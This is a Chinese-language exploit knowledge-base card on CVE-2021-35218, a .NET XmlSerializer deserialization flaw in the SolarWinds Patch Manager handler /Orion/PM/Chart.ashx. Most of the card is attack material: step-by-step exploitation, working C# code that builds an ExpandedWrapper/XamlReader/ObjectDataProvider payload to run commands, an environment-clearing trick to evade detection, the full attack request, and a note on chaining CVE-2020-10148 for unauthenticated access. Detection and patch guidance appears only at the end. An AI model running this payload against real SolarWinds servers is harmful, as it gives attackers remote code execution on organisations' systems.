---
id: web-dotnet-deser-solarwinds-pm-chart-ashx-xmlserializer-rce
title: SolarWinds Patch Manager CVE-2021-35218：/Orion/PM/Chart.ashx 的 tp 参数直通 Type.GetType 再 new XmlSerializer，用 ExpandedWrapper<XamlReader,ObjectDataProvider> 反序列化 RCE
type: scenario
domain: web
path: web/dotnet/deserialization
technique: solarwinds-pm-chart-xmlserializer-controlled-type-rce
tags:
- dotnet
- solarwinds
- patch-manager
- orion-platform
- xmlserializer
- deserialization
- expandedwrapper
- xamlreader
- objectdataprovider
- rce
cve:
- CVE-2021-35218
severity: critical
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V872
  verified_at: '2026-11-16T19:44:25+08:00'
  notes: '已对照原文与图01-07核对：JustAssembly diff（旧版 new XmlSerializer(Type.GetType(Request.QueryString["tp"]))，新版 ProcessRequestInternal 先 _friendlyTypes.ContainsKey 再用白名单类型）、7 个 _friendlyTypes 白名单、Chart.ashx 的 Orion_SCM_Chart : ScmChartImageHandler、Base64+Deflate 封装、ExpandedWrapper<XamlReader,ObjectDataProvider> PoC 构造均一致；图07 证明 w3wp 派生 ping localhost -t 且浏览器为 ADMIN 已登录会话（卡片已如实注明认证前提及未授权需结合 CVE-2020-10148 且作者未打通）。修正一处原理描述：原文 PoC 的 XAML 通过 ObjectDataProvider.ObjectInstance=已设 StartInfo 的 Process 触发 Start，而非 ObjectType=Process+MethodParameters，已同步改 staging/knowledge。原文仅给实测环境 Orion Platform HF1、PM 2020.2.5，未给受影响版本区间，不设 affected_versions。CVE-2021-35218 正确。dedup 仅命中自身，通用 gadget/Telerik 卡为 related 非同链；dup-scan 无涉及 pair。PoC 未在本机复跑。'
url: /docs/web/dotnet/deserialization/web-dotnet-deser-solarwinds-pm-chart-ashx-xmlserializer-rce/
draft: false
kb_aliases:
- CVE-2021-35218
- SolarWinds Patch Manager RCE
- Chart.ashx 反序列化
- ScmChartImageHandler
- Orion PM Chart
- XmlSerializer tp 参数
---

## 一句话结论

SolarWinds Patch Manager 的 `/Orion/PM/Chart.ashx`（`Orion_SCM_Chart : ScmChartImageHandler`）在未修复版本中把请求参数 `tp` 直接交给 `Type.GetType()` 并 `new XmlSerializer(type)`，再把 `chart` 参数 Base64 解码、Deflate 解压后的数据反序列化；攻击者将类型指定为 `ExpandedWrapper<XamlReader, ObjectDataProvider>`，让反序列化过程变成 `XamlReader.Parse` 解析内嵌对象并 `Process.Start`，在 w3wp 进程权限下执行任意命令（文章在已登录管理会话下实测 `ping localhost -t` 成功）。

## 原理

- **入口**：`Orion/PM/Chart.ashx` 的 `Orion_SCM_Chart` 继承 `SolarWinds.PM.Web.Charting.ScmChartImageHandler`，后者实现 `IHttpHandler`，所有请求进入 `ProcessRequest`。
- **漏洞代码（旧版）**：`ProcessRequest` 中直接 `XmlSerializer xmlSerializer = new XmlSerializer(Type.GetType(context.Request.QueryString["tp"]))`，然后 `Base64Helper.Base64Decode(context.Request.QueryString["chart"])` → `DeflateStream(..., Decompress)` → `xmlSerializer.Deserialize(XmlReader.Create(deflateStream))`。`tp` 完全来自请求，类型选择权在攻击者手里；`chart` 是压缩后的 XmlSerializer 序列化数据。
- **补丁对比**：新版把 `tp` 改为从私有 `_friendlyTypes` 字典（`NodesHealthOverviewSerializableChartInfo`、`TopXXPatchesMissingSerializableChartInfo`、`UpdateNodesDetailSerializableChartInfo`、`UpdateNodesSummarySerializableChartInfo`、`WUSNodeUpdatesDetailSerializableChartInfo`、`WUSNodeUpdatesSummarySerializableChartInfo`、`WUSNodesOSOverviewSerializableChartInfo` 共 7 个白名单类型）中取，并用 `ContainsKey` 校验后才创建序列化器，说明漏洞点正是旧版的 `Type.GetType(tp)`。
- **利用 gadget**：`System.Data.Services.Internal.ExpandedWrapper<XamlReader, ObjectDataProvider>` 在 XmlSerializer 反序列化时会实例化 `XamlReader` 与 `ObjectDataProvider`，并在属性赋值后调用 `XamlReader.Parse(ProjectedProperty0.MethodParameters[0])`；传入的 XAML 中 `ObjectDataProvider` 的 `ObjectInstance` 为已设置 `StartInfo`（`cmd /c <命令>`）的 `Process` 对象、`MethodName=Start`，反序列化后调用 `Process.Start` 完成进程启动（原文用 `XamlWriter.Save(odp)` 生成该段 XAML）。详细的通用原理与 XML 结构见 [[web-dotnet-deser-xmlserializer-type-expandedwrapper-xamlreader-odp]]。
- **为什么是 RCE**：反序列化在 IIS 的 w3wp 工作进程内发生，`Process.Start` 继承其服务账户身份；文章在 Process Explorer 中看到 target 的 w3wp.exe 子进程 ping.exe（`ping localhost -t`），证明命令已执行。

## 触发条件

- 目标运行存在该 handler 的 SolarWinds Patch Manager / Orion Platform 版本（文章实测环境为 Orion Platform HF1、PM 2020.2.5；原文未给出受影响版本区间，升级到含 `_friendlyTypes` 白名单的补丁即可修复）。
- 能访问 `/Orion/PM/Chart.ashx` 并通过认证（文章在已登录 SolarWinds 管理界面后复现；作者指出未授权利用需结合 CVE-2020-10148 身份验证绕过，但其本人尝试未成功，文章未打通未授权路径）。
- 目标进程可加载 `System.Data.Services`、`PresentationFramework` 等 .NET Framework 程序集（默认 Windows/.NET Framework 环境具备）。

## 利用步骤

1. 确认目标存在 `/Orion/PM/Chart.ashx` 且可访问（未登录时应被登录页/认证拦截；按文章，未授权需要先链 CVE-2020-10148，本文未验证）。
2. 在本地 .NET 构造 payload：创建 `ExpandedWrapper<XamlReader, ObjectDataProvider>`，`ProjectedProperty0` 的 `MethodName=Parse`，`MethodParameters` 加入一段 XAML（由 `ObjectDataProvider` + `ProcessStartInfo` 经 `XamlWriter.Save` 生成），`ObjectInstance` 为 `XamlReader` 实例。
3. 用 `new XmlSerializer(expandedWrapper.GetType())` 序列化到内存流，Deflate 压缩后 Base64（文章用 `HttpServerUtility.UrlTokenEncode`）编码。
4. 将 `tp` 设为 ExpandedWrapper 的程序集限定类型名（URL 编码），`chart` 设为上一步编码结果，发送 GET 请求。
5. 服务端反序列化即执行 XAML 中的命令；文章用 `ping localhost -t` 在 Process Explorer 中确认 w3wp 派生出 ping.exe，返回页面同时出现 `Unable to cast object of type 'ExpandedWrapper...' to type 'SerializableChartInfo'` 错误（不影响执行）。

## PoC

最小化 payload 构造（C#）：

```csharp
ProcessStartInfo psi = new ProcessStartInfo();
psi.FileName = "cmd";
psi.Arguments = "/c ping localhost -t";
// 可选：清空环境变量，绕部分检测
StringDictionary dict = new StringDictionary();
psi.GetType().GetField("environmentVariables", BindingFlags.Instance | BindingFlags.NonPublic)
   .SetValue(psi, dict);
ObjectDataProvider odp = new ObjectDataProvider();
odp.MethodName = "Start";
odp.IsInitialLoadEnabled = false;
odp.ObjectInstance = new Process { StartInfo = psi };
string xamlpayload = XamlWriter.Save(odp);

var ew = new ExpandedWrapper<XamlReader, ObjectDataProvider>();
ew.ProjectedProperty0 = new ObjectDataProvider {
    MethodName = "Parse",
    ObjectInstance = new XamlReader()
};
ew.ProjectedProperty0.MethodParameters.Add(xamlpayload);

var ser = new XmlSerializer(ew.GetType());
using var ms = new MemoryStream();
using (var ds = new DeflateStream(ms, CompressionMode.Compress)) ser.Serialize(ds, ew);
string chart = HttpServerUtility.UrlTokenEncode(Encoding.UTF8.GetBytes(Convert.ToBase64String(ms.ToArray())));
```

请求（`tp` 需整段 URL 编码）：

```http
GET /Orion/PM/Chart.ashx?tp=System.Data.Services.Internal.ExpandedWrapper`2[[System.Windows.Markup.XamlReader, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35],[System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35]], System.Data.Services, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089&chart=<Base64(Deflate(XmlSerializer(ExpandedWrapper)))> HTTP/1.1
Host: target:8787
Cookie: <已认证会话>
```

## 变体与关联

- 通用 gadget 与完整 XML 结构：[[web-dotnet-deser-xmlserializer-type-expandedwrapper-xamlreader-odp]]；同 gadget 的其它产品入口：[[web-dotnet-deser-telerik-reporting-xmlserializer-type-expandedwrapper-xamlreader]]、[[web-dotnet-deser-ajaxpro-cve-2021-23758-objectdataprovider]]。
- 其它 .NET XmlSerializer 可控类型入口可套用同一根类型；若目标只允许部分类型，可尝试其它 `ExpandedWrapper`/`ObjectDataProvider` 变体或 `xsi:type` 多态注入。
- 数据封装变体：文章为 Base64 + Deflate（`Base64Helper.Base64Decode` + `DeflateStream`），其它实现可能是明文 XML 或 gzip，按反序列化前处理链调整编码。
- 未授权链：CVE-2021-35218 与 CVE-2020-10148 组合可实现未认证利用（文章未验证，引用作者说法）。

## 检测与防御

- 升级 SolarWinds Patch Manager / Orion Platform 到包含 `_friendlyTypes` 白名单的修复版本；若无法升级，限制 `/Orion/PM/Chart.ashx` 的访问来源与登录要求。
- WAF/日志检测：`/Orion/PM/Chart.ashx` 请求中 `tp` 含 `ExpandedWrapper`、`ObjectDataProvider`、`XamlReader` 等类型名或 `chart` 为超长 Base64；未认证访问该 handler。
- 主机侧：w3wp.exe（SolarWinds 应用池）出现 cmd.exe/powershell.exe/ping.exe 等异常子进程；Orion 服务账户权限过大的环境重点告警。
- 代码审计：全局搜索 `new XmlSerializer(Type.GetType(`、`XmlSerializer(Type.GetType(request` 等模式，统一改为固定类型或白名单。
